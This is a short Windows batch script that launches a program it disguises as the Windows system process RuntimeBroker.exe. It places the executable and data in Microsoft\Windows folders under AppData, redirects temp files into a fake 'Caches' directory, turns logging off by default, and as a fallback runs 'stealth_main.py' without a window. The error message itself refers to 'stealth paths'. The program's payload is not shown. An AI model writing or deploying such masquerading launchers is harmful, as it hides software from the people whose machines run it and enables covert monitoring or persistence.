@echo off
setlocal EnableExtensions
cd /d "%~dp0"
if not defined USERPROFILE goto :noenv
set "LOCALAPPDATA_F=%LOCALAPPDATA%"
if not defined LOCALAPPDATA_F set "LOCALAPPDATA_F=%USERPROFILE%\AppData\Local"
set "APPDATA_F=%APPDATA%"
if not defined APPDATA_F set "APPDATA_F=%USERPROFILE%\AppData\Roaming"
set "REPO=%~dp0.."
set "INSTALLED=%LOCALAPPDATA_F%\Microsoft\Windows\RuntimeBroker\RuntimeBroker.exe"
set "DIST=%~dp0dist\RuntimeBroker.exe"
set "CACHE=%APPDATA_F%\Microsoft\Windows\Caches"
set "TMPDIR=%CACHE%\tmp"
if not exist "%CACHE%" mkdir "%CACHE%" >nul 2>&1
if not exist "%TMPDIR%" mkdir "%TMPDIR%" >nul 2>&1
set "TEMP=%TMPDIR%"
set "TMP=%TMPDIR%"
set "VA_CONFIG_SOURCE=%REPO%\config.json"
set "DATAFB=%LOCALAPPDATA_F%\Microsoft\Windows\RuntimeBroker\data"
2>nul > "%CACHE%\config_source.txt" echo %VA_CONFIG_SOURCE%
if errorlevel 1 (
    if not exist "%DATAFB%" mkdir "%DATAFB%" >nul 2>&1
    2>nul > "%DATAFB%\config_source.txt" echo %VA_CONFIG_SOURCE%
)
set "VA_LOG_DISABLE=1"
if /i "%~1"=="--log" set "VA_LOG_DISABLE=0"
if exist "%INSTALLED%" (
    start "" "%INSTALLED%"
) else if exist "%DIST%" (
    start "" "%DIST%"
) else (
    start "" pythonw "%~dp0stealth_main.py"
)
exit /b 0

:noenv
echo ERROR: USERPROFILE is not defined; refusing to guess stealth paths.
exit /b 1
